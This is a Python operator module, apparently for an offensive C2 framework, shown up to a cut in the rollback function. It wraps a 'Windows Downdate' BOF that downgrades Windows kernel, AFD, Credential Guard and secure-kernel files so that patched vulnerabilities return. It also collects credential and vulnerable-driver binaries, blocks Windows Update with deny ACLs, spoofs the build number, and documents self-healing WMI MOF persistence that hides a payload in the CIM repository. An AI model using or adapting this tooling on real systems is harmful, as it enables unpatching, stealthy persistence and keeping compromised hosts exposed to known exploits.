"""Maelstrom downdate — Windows Downdate BOF (unpatch via Pending.xml/poqexec) + build spoof + driver collector.

Better than upstream Leviev PoC:
- suite-coherent WinSxS resolution (one shared oldest revision for the whole file group, refuses mixed-CU by default)
- backup of current files before staging + manifest-driven `downdate rollback` (also restores TrustedInstaller start type)
- explicit --confirm gate for real stage/rollback/spoof; --dry-run validates without writing; NO auto-reboot without --reboot
- auto upload of older source binaries straight from Kali disk to target staging dir before BOF runs
- `downdate collect` copies target drivers/DLLs to target staging and automatically pulls them to teamserver loot via download

Dual MOP (tools/mop.py script registry) and GUI (Load Script, no module-level Packer needed).
"""
from maelstrom import Demon, RegisterCommand

try:
    from maelstrom import CTX as _CTX_IMPORTED
except ImportError:
    _CTX_IMPORTED = None

CTX = _CTX_IMPORTED if _CTX_IMPORTED is not None else {}

import __main__
import builtins
import hashlib
import time
import base64
import http.client
import json
import os
import re
import shutil
from struct import pack
from urllib.parse import urlparse


def _ctx_get(key, default=None):
    try:
        if isinstance(CTX, dict):
            return CTX.get(key, default)
        return CTX[key] if key in CTX else default
    except Exception:
        return default


def _make_packer():
    import maelstrom as _m
    cls = getattr(_m, "Packer", None)
    if cls is None:
        cls = getattr(__main__, "Packer", None)
    if cls is None:
        cls = getattr(builtins, "Packer", None)
    if cls is None:
        class _FallbackPacker:
            def __init__(self):
                self.buf = b""
                self.size = 0
            def addint(self, v):
                self.buf += pack("<i", int(v))
                self.size += 4
            def addstr(self, s):
                b = str(s or "").encode("utf-8")
                self.buf += pack("<L", len(b) + 1) + b + b"\x00"
                self.size += 4 + len(b) + 1
            def getbuffer(self):
                return pack("<L", self.size) + self.buf
        cls = _FallbackPacker
    return cls()


CMD_INFO, CMD_STAGE, CMD_ROLLBACK, CMD_COLLECT, CMD_SPOOF, CMD_LOCKDOWN, CMD_UNLOCK = 0, 1, 2, 3, 4, 5, 6
F_REBOOT, F_DRYRUN, F_COHERENT, F_FORCE, F_NO_TI_START, F_RESTORE_VER, F_LK_SOFT, F_CLEAR_PENDING, F_LK_STOP = 1, 2, 4, 8, 16, 32, 64, 128, 256
F_COL_FIND, F_COL_ALL, F_COL_CLEANSTAGE, F_COL_LIST = 512, 1024, 2048, 4096

SYS32 = "C:\\Windows\\System32"

PRESETS = {
    # Core kernel suite without .mui (language resource only; omitting .mui makes suite coherence stricter on code files)
    "kernel": [
        SYS32 + "\\ntoskrnl.exe",
        SYS32 + "\\ci.dll",
        SYS32 + "\\drivers\\ntfs.sys",
        SYS32 + "\\drivers\\fltmgr.sys",
    ],
    # Full upstream Kernel-Suite preset including MUI files
    "kernel-suite": [
        SYS32 + "\\ntoskrnl.exe",
        SYS32 + "\\drivers\\ntfs.sys",
        SYS32 + "\\drivers\\en-US\\ntfs.sys.mui",
        SYS32 + "\\drivers\\FltMgr.sys",
        SYS32 + "\\drivers\\en-US\\FltMgr.sys.mui",
        SYS32 + "\\ci.dll",
        SYS32 + "\\en-US\\ci.dll.mui",
    ],
    # CVE-2023-21768 AFD driver
    "afd": [SYS32 + "\\drivers\\afd.sys"],
    # Hyper-V hypervisor + loader suite
    "hv": [SYS32 + "\\hvax64.exe", SYS32 + "\\hvix64.exe", SYS32 + "\\hvloader.dll"],
    # Credential Guard EoP CVE-2022-34709 pair
    "credguard": [SYS32 + "\\KerbClientShared.dll", SYS32 + "\\LsaIso.exe"],
    # Secure kernel + CI.dll (uses oldest WinSxS versions, NOT upstream's crafted invalid_securekernel.exe)
    "sk": [SYS32 + "\\securekernel.exe", SYS32 + "\\ci.dll"],
}

COLLECT_PRESETS = {
    "afd": [SYS32 + "\\drivers\\afd.sys"],
    "clfs": [SYS32 + "\\drivers\\clfs.sys"],
    "lpe-drivers": [
        SYS32 + "\\drivers\\afd.sys",
        SYS32 + "\\drivers\\clfs.sys",
        SYS32 + "\\drivers\\ntfs.sys",
        SYS32 + "\\drivers\\http.sys",
        SYS32 + "\\drivers\\tcpip.sys",
        SYS32 + "\\win32k.sys",
        SYS32 + "\\win32kfull.sys",
        SYS32 + "\\drivers\\dxgkrnl.sys",
    ],
    "core": [
        SYS32 + "\\ntoskrnl.exe",
        SYS32 + "\\ci.dll",
        SYS32 + "\\ntdll.dll",
        SYS32 + "\\securekernel.exe",
        SYS32 + "\\lsass.exe",
        SYS32 + "\\drivers\\fltmgr.sys",
        SYS32 + "\\drivers\\ntfs.sys",
    ],
    "kernel": PRESETS["kernel"],
}

# Curated top-100 Windows-native binaries worth reverse-engineering / patch-diffing.
# Grouped by research theme so operators can pull either all 100 (`--preset top100`)
# or just one slice (e.g. `--preset top100-creds`). Bare filenames are intentional:
# the BOF auto-resolves them across System32\drivers, System32 and WinSxS.
TOP100_CATEGORIES = {
    # 12 network/SMB/RPC/HTTP kernel drivers (LPE, remote surfaces, taint/crypto parsing)
    "top100-net": [
        "afd.sys", "tcpip.sys", "netio.sys", "netbt.sys", "http.sys", "srvnet.sys",
        "srv2.sys", "mup.sys", "rdbss.sys", "nsiproxy.sys", "ndis.sys", "ws2ifsl.sys",
    ],
    # 12 filesystem, CLFS logging & kernel crypto/code-integrity binaries
    "top100-fs": [
        "clfs.sys", "ntfs.sys", "fastfat.sys", "exfat.sys", "refs.sys", "fltmgr.sys",
        "partmgr.sys", "volsnap.sys", "cng.sys", "ksecdd.sys", "ksecpkg.sys", "ci.dll",
    ],
    # 10 GUI / window manager / DirectX kernel & HID input drivers
    "top100-gui": [
        "win32k.sys", "win32kbase.sys", "win32kfull.sys", "dxgkrnl.sys", "dxgmms2.sys",
        "dxgmms1.sys", "condrv.sys", "kbdclass.sys", "mouclass.sys", "hidclass.sys",
    ],
    # 10 core kernel, Secure Kernel (VTL1), SkCI and Hyper-V hypervisor components
    "top100-kernel-secure": [
        "ntoskrnl.exe", "hal.dll", "ntdll.dll", "kdcom.dll", "securekernel.exe",
        "skci.dll", "hvix64.exe", "hvloader.dll", "winload.efi", "winload.exe",
    ],
    # 14 LSASS / Kerberos / Netlogon / NTLM / credential & SSP binaries
    "top100-creds": [
        "lsass.exe", "lsasrv.dll", "kerberos.dll", "kdcsvc.dll", "kdcpw.dll", "cryptdll.dll",
        "netlogon.dll", "samsrv.dll", "samlib.dll", "wdigest.dll", "msv1_0.dll", "tspkg.dll",
        "credssp.dll", "vaultcli.dll",
    ],
    # 6 Active Directory Domain Services / LDAP / directory database modules
    "top100-ad": [
        "ntdsai.dll", "ntdsa.dll", "wldap32.dll", "ntdsapi.dll", "dsparse.dll", "esent.dll",
    ],
    # 12 AD CS (certificate services) & crypto API modules
    "top100-adcs": [
        "certsrv.exe", "certca.dll", "certcli.dll", "certdb.dll", "certenc.dll", "certutil.exe",
        "certpdef.dll", "certxds.dll", "crypt32.dll", "cryptsp.dll", "bcrypt.dll", "ncrypt.dll",
    ],
    # 14 service manager, RPC/COM, print spooler & RDP/session modules
    "top100-services": [
        "services.exe", "rpcrt4.dll", "rpcss.dll", "ole32.dll", "combase.dll", "spoolsv.exe",
        "spoolss.dll", "win32spl.dll", "localspl.dll", "termsrv.dll", "mstscax.dll", "winsta.dll",
        "wtsapi32.dll", "userenv.dll",
    ],
    # 8 Windows Update / installer / servicing executables & libraries (incl. dpx.dll TrustedDpx)
    "top100-update": [
        "wuaueng.dll", "wuapi.dll", "WaaSMedicSvc.dll", "usoapi.dll",
        "dpx.dll", "msiexec.exe", "msi.dll", "poqexec.exe",
    ],
    # 2 storage bus/NVMe drivers -> total across categories: 12+12+10+10+14+6+12+14+8+2 = 100
    "top100-storage": ["storport.sys", "stornvme.sys"],
}

# Flatten all categories in declared order, deduplicated by lowercased filename.
_TOP100_FLAT = []
_seen_top100 = set()
for _cat_files in TOP100_CATEGORIES.values():
    for _fn in _cat_files:
        if _fn.lower() not in _seen_top100:
            _seen_top100.add(_fn.lower())
            _TOP100_FLAT.append(_fn)

# Invariant check: top100 must literally contain 100 distinct files (fail loudly on edit mistakes).
assert len(_TOP100_FLAT) == 100, "top100 preset must contain exactly 100 distinct files (got %d)" % len(_TOP100_FLAT)

COLLECT_PRESETS["top100"] = list(_TOP100_FLAT)
for _pname, _flist in TOP100_CATEGORIES.items():
    COLLECT_PRESETS[_pname] = list(_flist)
# 'storage' slice is tiny so it is listed in presets but not asserted separately.

# Classic vulnerable third-party BYOVD driver filenames commonly present on hosts with vendor tools
# (missing ones are reported and skipped cleanly by the BOF, never fatal to a batch).
COLLECT_PRESETS["byovd"] = [
    "dbutil_2_3.sys", "dbutil.sys", "rtcore64.sys", "rtcore32.sys", "gdrv.sys", "gdrv2.sys",
    "asmmap64.sys", "asmmap.sys", "iqvw64e.sys", "iqvw32e.sys", "winring0x64.sys", "winring0.sys",
    "winring0_1_2_0.sys", "msio64.sys", "msio32.sys", "asupio64.sys", "cpuz143_x64.sys", "cpuz_x64.sys",
    "tvicport.sys", "speedfan.sys", "ene.sys", "glckio2.sys", "evga.sys",
]

HELP_TEXT = r"""downdate — Windows component downgrade via Windows Update (Pending.xml + poqexec), build spoof & driver collector

Usage:
  downdate info
  downdate presets
  downdate stage (--preset NAME | --file DST [--src SRC] | --pair SRC=DST) [flags]
  downdate rollback [--backup-dir DIR] [--reboot] [--reboot-timeout SEC] --confirm
  downdate collect (--preset PNAME | --file SPEC [--file SPEC...] | --find PATTERN) [flags]
    SPEC: full path OR bare filename (auto-resolved in System32\drivers, System32, WinSxS/DriverStore).
    Selection (combinable / repeatable):
      --preset NAME     collect preset (repeatable). Run `downdate presets` to see all names.
      --file SPEC       explicit file path or bare name (repeatable)
      --find PAT        find .sys matching PAT in System32\drivers and Program Files (EDR drivers etc.)
      --all             collect ALL distinct versions from WinSxS + DriverStore (version-suffixed names)
    Modes & batching:
      --list / --dry-run   PLAN ONLY: list resolved candidates, sizes and versions; 0 bytes written on target
      --batch-size N       files per BOF batch 1..64 (default 32) — supports top100 & large lists in chunks
      --bof-wait SEC       per-batch BOF timeout (default 120, 180 with --all/--find)
      --non-threaded       (default ON) standard non-threaded BOF on implant C2 thread — safest for batches
      --threaded           opt-in BOF worker thread (batches are still strictly serialized by wait-until-done)
    Filters (applied before download; filtered staging still cleaned up):
      --include SUBSTR     keep only paths containing SUBSTR (repeatable, case-insensitive)
      --exclude SUBSTR     drop paths containing SUBSTR (repeatable, case-insensitive)
      --only-ext .sys,.dll keep only given extensions (comma-separated)
      --max-size MB        skip downloading files larger than MB
    Download, library & cleanup:
      --outdir DIR      base staging dir on target (default C:\Users\Public\downdate-collect)
      --no-download     leave files staged on target (no auto-download, no staging cleanup)
      --keep-staging    download but leave staged copies on target (default: clean staged copies after verified download)
      --lib DIR         also copy verified files into local Kali library DIR + write MANIFEST.sha256 (sha256sum -c ready)
      --skip-existing   skip download when an identical verified SHA-256 is already in --lib (default lib: ~/downdate-library)
      --dl-timeout SEC  per-file MOP download task timeout (default 240; large C2 chunk transfers need patience)
    Security/proof: SeBackupPrivilege + SeRestorePrivilege + SeTakeOwnershipPrivilege + full share flags;
    SHA-256 computed in C in-stream on target, re-verified on loot on Kali, indexed in downdate_reverse_index.json.
  downdate spoof --build NUM --ubr NUM [--dry-run] --confirm
  downdate spoof --restore --confirm
  downdate lockdown [--soft] [--stop-services] [--dry-run] --confirm
  downdate unlock [--light] [--clear-pending] [--dry-run] --confirm
  downdate persist --method mof --file LOCAL_PAYLOAD.exe [--name WinModHost] [--interval 60]
                   [--drop-path C:\\ProgramData\\WinModHost.exe] [--cls CIM_VaultRecord] [--ns root\\cimv2] [--dry-run]
  downdate persist --method mof status --name WinModHost
  downdate persist --method mof clean --name WinModHost [--clean-cls] [--remove-drop]

mof persistence (inspired by DEF CON 34 "A Provider for the MOFia" research space + our mofstore BOF):
  - Payload binary is stored base64-encoded INSIDE the WMI CIM repository (OBJECTS.DATA) under
    a custom class instance (key = --key or --name), NOT sitting on disk as an EXE at rest.
    mofcomp compiles the temporary .mof and it is deleted IMMEDIATELY (<1s). No #PRAGMA AUTORECOVER
    is used, so no deleted path is left in WMI autorecover settings.
  - Persistence trigger is a PERMANENT WMI event subscription in root\\subscription:
    __EventFilter (timer on Win32_LocalTime every --interval seconds, default 60) +
    CommandLineEventConsumer + __FilterToConsumerBinding. Survives reboots on its own.
  - When triggered, the consumer checks if the payload process is already running; if NOT, it
    re-extracts the payload straight from the CIM repository to --drop-path and launches it.
    -> Self-heals after process kill, file deletion from disk, and system reboot.
  - All store / mofcompile / subscription-status / clean operations run inside the mofstore BOF
    (InlineExecute, pure C COM IWbemServices + hidden mofcomp pipe) — NO PowerShell on the C2 task
    line and NO file uploads needed for management.

Presets (stage, default --src auto from WinSxS):
  kernel       ntoskrnl.exe, ci.dll, ntfs.sys, fltmgr.sys (code files, suite-coherent)
  kernel-suite full Leviev Kernel-Suite including .mui files
  afd          afd.sys (CVE-2023-21768 target family)
  hv           hvax64.exe, hvix64.exe, hvloader.dll
  credguard    KerbClientShared.dll, LsaIso.exe
  sk           securekernel.exe, ci.dll

Flags for stage:
  --src auto|PATH     'auto' (default) picks oldest revision from C:\Windows\WinSxS.
                      If SRC exists on Kali filesystem it is uploaded to target automatically first.
  --coherent          (default ON for multi-file presets) require ONE shared WinSxS revision across group
  --force             allow mixed-revision fallback / source >= destination / VBS warning override
  --dry-run           validate plan, versions, coherence and show commands — write NOTHING to disk/registry
  --backup-dir DIR    default C:\ProgramData\downdate\backup (copies kept, never overwritten by later runs)
  --no-ti-start       do not change TrustedInstaller service start type
  --reboot            reboot host after staging (default OFF — you must reboot manually)
  --reboot-timeout S  seconds before reboot when --reboot given (default 5)
  --confirm           required for real stage/rollback/spoof

collect presets: top100 (100 curated files), top100-net/fs/gui/kernel-secure/creds/ad/adcs/services/update/storage,
  byovd (classic vulnerable third-party .sys names), lpe-drivers, afd, clfs, core, kernel
  In MOP, collect automatically downloads staged copies to teamserver loot via native `download`.
  Files are copied with sharing flags (SeBackup not required for readable system drivers/DLLs; works as admin/SYSTEM).

lockdown modes (protect Windows Update from auto-patching after/before downgrade):
  default (HARD): Start=4 for wuauserv, UsoSvc, WaaSMedicSvc, BITS, DoSvc (+ uhssvc if present),
                  ACL Deny on service registry keys (no writes/creates/deletes even for SYSTEM),
                  AU\NoAutoUpdate=1 and AUOptions=1 policies. Fast & session-safe by default (no blocking ControlService).
                --stop-services  also try to stop running services via ControlService (opt-in: can block on SCM locks).
                  Original Start values and full original DACLs are backed up once in
                  C:\ProgramData\downdate\lockdown\ (never overwritten by repeat lockdowns).
  --soft        same but WITHOUT registry ACL Deny (services can be reconfigured by admin).
  unlock (default = STRONG 'pewniaczek', works even WITHOUT our backup or against other blockers):
                takes ownership of service keys when needed (WRITE_OWNER / SeTakeOwnershipPrivilege),
                writes a fresh clean DACL (Full Control for SYSTEM & Administrators, read for Everyone) removing
                ALL Deny ACEs even from broken/empty DACLs, restores Start via BOTH registry and SCM with
                read-back verification, restores original key owner from backup if present, cleans blocking policies (NoAutoUpdate, AUOptions, SetDisableUXWUAccess,
                DisableWindowsUpdateAccess), verifies TrustedInstaller not disabled, checks wuaueng.dll/wuapi.dll/
                WaaSMedicSvc.dll (restores from *_BAK.dll/.bak/.old if renamed by a blocker), enables key WU/Orchestrator/
                WaaSMedic scheduled tasks and trigger-starts core update services. Prints PASS/PARTIAL summary.
  --light       skips restoring original key owner from backup (still cleans DACLs, Start and policies).
  --clear-pending  also remove PoqexecCmdline and PendingXmlIdentifier (cancels our staged Pending.xml before reboot).
  --dry-run     show exact plan and write nothing.

Note: reboot drops current C2 session. Install backup persistence BEFORE rebooting (see README/operator notes).
      `spoof` changes registry CurrentBuild/CurrentBuildNumber/UBR only; RtlGetVersion still returns ntoskrnl version.
"""


def _kit_dir():
    cands = []
    env = os.environ.get("MAELSTROM_DOWNDATE")
    if env:
        cands.append(env)
    try:
        cands.append(os.path.dirname(os.path.abspath(__file__)))
    except (NameError, TypeError):
        pass
    cands.append(os.path.expanduser("~/github/maelstrom/modules/downdate"))
    for d in cands:
        if d and os.path.isfile(os.path.join(d, "ObjectFiles", "downdate.x64.o")):
            return os.path.abspath(d)
    for d in cands:
        if d:
            return os.path.abspath(d)
    return os.path.expanduser("~/github/maelstrom/modules/downdate")


def _is_x64(demon):
    return (demon.ProcessArch or "x64").lower() in ("x64", "x86_64", "amd64")


def _mop_token():
    tok = os.environ.get("MAELSTROM_MOP_TOKEN", "").strip()
    if tok:
        return tok
    p = os.path.expanduser("~/github/maelstrom/data/mop.token")
    try:
        if os.path.isfile(p):
            return open(p, "r", encoding="utf-8").read().strip()
    except OSError:
        pass
    return ""


def _mop_http_task(demonID, cmd, args, line, wait=60):
    """Send native MOP task with explicit JSON args (space-safe) to TS MOP endpoint. Returns (ok, data)."""
    base = os.environ.get("MAELSTROM_MOP_URL") or "http://127.0.0.1:40157"
    if "://" not in base:
        base = "http://" + base
    u = urlparse(base)
    host = u.hostname or "127.0.0.1"
    port = u.port or 40157
    tok = _mop_token()
    headers = {"Content-Type": "application/json"}
    if tok:
        headers["Authorization"] = "Bearer " + tok
    body = {"cmd": cmd, "line": line, "args": args, "confirm": True, "wait": int(wait)}
    try:
        if u.scheme == "https":
            conn = http.client.HTTPSConnection(host, port, timeout=int(wait) + 20, context=None)
        else:
            conn = http.client.HTTPConnection(host, port, timeout=int(wait) + 20)
        conn.request("POST", "/v1/sessions/%s/tasks" % demonID, body=json.dumps(body), headers=headers)
        res = conn.getresponse()
        raw = res.read().decode("utf-8", "replace")
        conn.close()
        try:
            data = json.loads(raw)
        except Exception:
            data = {"raw": raw}
        return (200 <= res.status < 300), data
    except Exception:
        return False, {}


def _mop_http_get(path, timeout_s=30):
    """GET a Maelstrom MOP HTTP JSON endpoint using token from mop.token file (token never printed).

    Used for polling GET /v1/tasks/<task_id>?wait=... until a BOF batch reaches state == 'done'
    before the wrapper queues the next batch on the same target.
    """
    base = os.environ.get("MAELSTROM_MOP_URL") or "http://127.0.0.1:40157"
    if "://" not in base:
        base = "http://" + base
    u = urlparse(base)
    host = u.hostname or "127.0.0.1"
    port = u.port or 40157
    headers = {}
    tok = _mop_token()
    if tok:
        headers["Authorization"] = "Bearer " + tok
    try:
        if u.scheme == "https":
            conn = http.client.HTTPSConnection(host, port, timeout=int(timeout_s))
        else:
            conn = http.client.HTTPConnection(host, port, timeout=int(timeout_s))
        conn.request("GET", path, headers=headers)
        res = conn.getresponse()
        raw = res.read().decode("utf-8", "replace")
        conn.close()
        if 200 <= res.status < 300:
            try:
                return json.loads(raw)
            except Exception:
                return None
        return None
    except Exception:
        return None


def _extract_output_text(obj, depth=0):
    if depth > 5 or obj is None:
        return ""
    if isinstance(obj, str):
        s = obj
        try:
            dec = base64.b64decode(s, validate=False).decode("utf-8")
            if dec and dec.strip():
                s = dec
        except Exception:
            pass
        try:
            v = json.loads(s)
            return _extract_output_text(v, depth + 1)
        except Exception:
            pass
        if isinstance(obj, str) and obj.startswith("{") and '"Output"' in obj:
            return ""
        return obj
    if isinstance(obj, list):
        parts = []
        for item in obj:
            t = _extract_output_text(item, depth + 1)
            if t:
                parts.append(t)
        return "".join(parts)
    if isinstance(obj, dict):
        if isinstance(obj.get("outputs"), list):
            return _extract_output_text(obj["outputs"], depth + 1)
        if isinstance(obj.get("data"), dict):
            return _extract_output_text(obj["data"], depth + 1)
        for k in ("Output", "output", "Message", "message", "text", "stdout"):
            v = obj.get(k)
            if isinstance(v, str) and v:
                return _extract_output_text(v, depth + 1)
        for k in ("result", "data", "task"):
            v = obj.get(k)
            if isinstance(v, dict):
                r = _extract_output_text(v, depth + 1)
                if r:
                    return r
    return ""


def _parse_kv(demon, param, spec_bool, spec_val):
    cfg = {v: False for v in spec_bool.values()}
    for v in spec_val.values():
        cfg[v] = None
    cfg["_pos"] = []
    items = [str(x) for x in param]
    i = 0
    while i < len(items):
        tok = items[i]
        low = tok.lower()
        if low in spec_bool:
            cfg[spec_bool[low]] = True
            i += 1
            continue
        if low in spec_val:
            key = spec_val[low]
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "%s requires a value" % tok)
                return None
            cfg[key] = items[i + 1]
            i += 2
            continue
        if low == "--confirm":
            i += 1
            continue
        if low.startswith("--"):
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown flag %s" % tok)
            return None
        cfg["_pos"].append(tok)
        i += 1
    return cfg


# Terminal states of a Maelstrom task we know from MOP /v1/tasks responses. Anything else
# (notably "sent" / "queued") means the task may STILL be executing on the target.
_TASK_NONTERMINAL = ("sent", "queued", "pending", "running", "dispatched")


def _wait_task_done(res, max_extra_wait_s=180):
    """Ensure an InlineExecute task JSON has reached terminal state before next BOF is queued.

    CoffeeLdr keeps process-global output buffers. If wrapper fires batch 2 while batch 1's BOF
    is still finishing output/cleanup on target, concurrent BOFs corrupt shared state (observed
    as 0xc0000005 crash in Demon process on Windows Server 2025). So we long-poll
    GET /v1/tasks/<id>?wait=... until state is no longer non-terminal.
    Returns the last seen task dict (may still be non-terminal if deadline exhausted).
    """
    if not isinstance(res, dict):
        return res
    deadline = time.time() + max(0, int(max_extra_wait_s))
    cur = res
    while isinstance(cur, dict) and str(cur.get("state", "sent")) in _TASK_NONTERMINAL:
        tid = cur.get("task_id")
        remaining = deadline - time.time()
        if not tid or remaining <= 0:
            break
        step = int(min(15, max(1, remaining)))
        got = _mop_http_get("/v1/tasks/%s?wait=%d" % (tid, step), timeout_s=step + 20)
        if isinstance(got, dict):
            cur = got
        else:
            time.sleep(2)
    return cur


def _run_bof(demon, label, cmd_id, flags, timeout, backup_dir, out_dir, pairs, sbuild="", ubr=0, wait=120, threaded=False):
    """Pack and execute downdate BOF through Maelstrom InlineExecute and WAIT for task completion.

    `threaded=False` (default) uses Maelstrom's standard non-threaded BOF execution on the
    implant C2 thread — safe and non-overlapping. `threaded=True` is opt-in only; even then
    `_wait_task_done` blocks until task state reaches 'done' so batches never overlap.
    `CTX["wait"]` is set for this call and always restored afterwards.
    """
    obj = os.path.join(_kit_dir(), "ObjectFiles", "downdate.x64.o")
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "missing BOF %s — run make -C modules/downdate" % obj)
        return False

    # Wire format matches BeaconDataParse order in downdate.c:
    #   cmd, flags, timeout (ints), bdir, odir (strings), count (int), sbuild (string), ubr (int),
    #   then `count` (src, dst) string pairs, whole block prefixed with <L total byte length.
    pk = _make_packer()
    pk.addint(cmd_id)
    pk.addint(flags)
    pk.addint(int(timeout))
    pk.addstr(backup_dir or "")
    pk.addstr(out_dir or "")
    pk.addint(len(pairs))
    pk.addstr(sbuild or "")
    pk.addint(int(ubr))
    for src, dst in pairs:
        pk.addstr(src)
        pk.addstr(dst)

    buf = pk.getbuffer()

    CTX["script_line"] = label
    CTX["task_line"] = label
    CTX["error"] = ""
    prev_wait = _ctx_get("wait")
    try:
        CTX["wait"] = int(wait)
        TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, label)
        demon.InlineExecute(TaskID, "go", obj, buf, bool(threaded))
    finally:
        CTX["wait"] = prev_wait

    res = _ctx_get("last")
    if res is None and not CTX.get("error"):
        return TaskID
    # Block until target task actually finishes (prevents overlapping BOFs in batch mode).
    return _wait_task_done(res, max_extra_wait_s=max(int(wait), 120))


def dd_info(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    return _run_bof(demon, "downdate info", CMD_INFO, 0, 5, "", "", [], wait=45)


def dd_presets(demonID, *param):
    """List stage/collect presets concisely, or print full contents of a single named preset."""
    demon = Demon(demonID)
    want = str(param[0]).strip() if param else ""
    if want:
        for table_name, table in (("stage", PRESETS), ("collect", COLLECT_PRESETS)):
            if want in table:
                flist = table[want]
                body = "\n".join("  %3d. %s" % (i + 1, x) for i, x in enumerate(flist))
                demon.ConsoleWrite(demon.CONSOLE_INFO, "%s preset '%s' (%d files):\n%s" % (table_name, want, len(flist), body))
                return True
        demon.ConsoleWrite(demon.CONSOLE_INFO, "Unknown preset '%s' — run `downdate presets` for names." % want)
        return False

    lines = ["downdate stage presets (src defaults to auto = oldest WinSxS revision):"]
    for k, v in sorted(PRESETS.items()):
        lines.append("  %-18s (%d files) %s" % (k, len(v), ", ".join(os.path.basename(p) for p in v[:8])))
    lines.append("downdate collect presets (run `downdate presets <name>` to list every file):")
    for k, v in sorted(COLLECT_PRESETS.items()):
        if len(v) <= 10:
            preview = ", ".join(os.path.basename(p) for p in v)
        else:
            preview = ", ".join(os.path.basename(p) for p in v[:8]) + ", ... (+%d more)" % (len(v) - 8)
        lines.append("  %-22s (%d files) %s" % (k, len(v), preview))
    lines.append("Tip: presets can be repeated on collect: downdate collect --preset top100-adcs --preset top100-creds")
    demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(lines))
    return True


def _parse_pairs(demon, cfg, presets):
    pairs = []
    preset = cfg.get("preset")
    if preset:
        if preset not in presets:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown preset %r — run `downdate presets`" % preset)
            return None
        for dst in presets[preset]:
            pairs.append([cfg.get("src") or "auto", dst])
    for f in cfg.get("_files") or []:
        pairs.append([cfg.get("src") or "auto", f])
    for p in cfg.get("_pairs") or []:
        if "=" not in p:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "--pair expects SRC=DST (e.g. auto=C:\\Windows\\System32\\drivers\\afd.sys)")
            return None
        s, d = p.split("=", 1)
        pairs.append([s.strip() or "auto", d.strip()])
    # Support positional single pair: SRC DST or just DST
    pos = cfg.get("_pos") or []
    if pos:
        if len(pos) == 1:
            pairs.append(["auto", pos[0]])
        elif len(pos) == 2:
            pairs.append([pos[0], pos[1]])
        else:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "too many positional arguments — use --file / --pair / --preset")
            return None
    if cfg.get("src") and not preset and not cfg.get("_files") and not cfg.get("_pairs") and not pos:
        # --src with no --file? ignore gracefully
        pass
    if not pairs or len(pairs) > 16:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "need 1..16 files/pairs (presets, --file, --pair SRC=DST)")
        return None
    return pairs


def _upload_local_sources(demon, pairs):
    """For each src that is a file on Kali (not 'auto' and not Windows path), upload to target ProgramData staging."""
    uploaded = []
    for src, dst in pairs:
        if src.lower() == "auto" or not os.path.isfile(src):
            uploaded.append([src, dst])
            continue
        base = os.path.basename(src)
        remote = "C:\\ProgramData\\downdate\\src\\" + base
        line = "upload %s %s" % (src, remote)
        ok, data = _mop_http_task(demon.DemonID, "upload", {"local": src, "remote": remote}, line, wait=120)
        if ok and not (isinstance(data, dict) and data.get("error")):
            demon.ConsoleWrite(demon.CONSOLE_INFO, "[+] Uploaded local source %s -> %s" % (src, remote))
            uploaded.append([remote, dst])
        else:
            demon.ConsoleWrite(
                demon.CONSOLE_ERROR,
                "Auto-upload of local file %s failed (not on MOP HTTP or task error). Upload manually:\n  %s\n"
                "then pass the target path as --src." % (src, line),
            )
            return None
    return uploaded


def dd_stage(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    # Support `downdate --preset ...` direct via main dispatcher
    sb = {
        "--reboot": "reboot", "--dry-run": "dry", "--coherent": "coh", "--no-coherent": "nocoh",
        "--force": "force", "--no-ti-start": "noti", "--confirm": "confirm",
    }
    sv = {"--preset": "preset", "--src": "src", "--backup-dir": "bdir", "--reboot-timeout": "rtime"}
    items_clean = []
    files, prs = [], []
    i = 0
    while i < len(items):
        if items[i] in ("--file",):
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "--file requires path")
                return False
            files.append(items[i + 1]); i += 2; continue
        if items[i] in ("--pair",):
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "--pair requires SRC=DST")
                return False
            prs.append(items[i + 1]); i += 2; continue
        items_clean.append(items[i]); i += 1
    cfg = _parse_kv(demon, items_clean, sb, sv)
    if cfg is None:
        return False
    cfg["_files"] = files
    cfg["_pairs"] = prs

    pairs = _parse_pairs(demon, cfg, PRESETS)
    if not pairs:
        return False

    dry = bool(cfg["dry"])
    confirmed = bool(cfg.get("confirm")) or bool(_ctx_get("confirm")) or ("--confirm" in items)
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate stage modifies boot-time servicing. Pass --confirm (or use --dry-run first).")
        return False

    try:
        rtime = int(cfg.get("rtime") or 5)
    except ValueError:
        rtime = 5

    pairs = _upload_local_sources(demon, pairs)
    if pairs is None:
        return False

    flags = 0
    if cfg["reboot"] and not dry:
        flags |= F_REBOOT
    if dry:
        flags |= F_DRYRUN
    if cfg["coh"] or (not cfg["nocoh"] and len(pairs) > 1):
        flags |= F_COHERENT
    if cfg["force"]:
        flags |= F_FORCE
    if cfg["noti"]:
        flags |= F_NO_TI_START

    bdir = cfg.get("bdir") or ""
    label = "downdate stage" + (" DRY-RUN" if dry else "") + (" [preset %s]" % cfg["preset"] if cfg.get("preset") else "")
    return _run_bof(demon, label, CMD_STAGE, flags, rtime, bdir, "", pairs, wait=180)


def dd_rollback(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    sb = {"--reboot": "reboot", "--dry-run": "dry", "--no-ti-start": "noti", "--confirm": "confirm"}
    sv = {"--backup-dir": "bdir", "--reboot-timeout": "rtime"}
    files = []
    cleaned = []
    i = 0
    while i < len(items):
        if items[i] == "--file" and i + 1 < len(items):
            files.append(items[i + 1]); i += 2; continue
        cleaned.append(items[i]); i += 1
    cfg = _parse_kv(demon, cleaned, sb, sv)
    if cfg is None:
        return False
